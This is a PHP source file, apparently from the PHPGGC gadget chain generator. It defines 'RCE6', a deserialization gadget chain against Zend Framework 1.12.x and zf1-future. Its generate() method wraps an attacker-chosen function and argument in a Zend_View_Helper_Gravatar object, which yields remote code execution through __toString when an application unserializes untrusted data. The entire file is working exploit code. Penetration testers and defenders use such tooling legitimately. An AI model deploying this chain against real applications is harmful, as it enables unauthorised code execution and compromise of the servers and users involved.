<?php

namespace GadgetChain\ZendFramework;

class RCE6 extends \PHPGGC\GadgetChain\RCE\FunctionCall
{
    public static $version = '1.12.0 <= 1.12.20, zf1-future <= 1.28.0+';
    public static $vector = '__toString';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'The function is called on every attribute key and value of the image tag, so it
    also runs with "0", "src" and the Gravatar URL as argument, besides the parameter.';

    public function generate(array $parameters)
    {
        return new \Zend_View_Helper_Gravatar(
            $parameters['function'],
            $parameters['parameter']
        );
    }
}
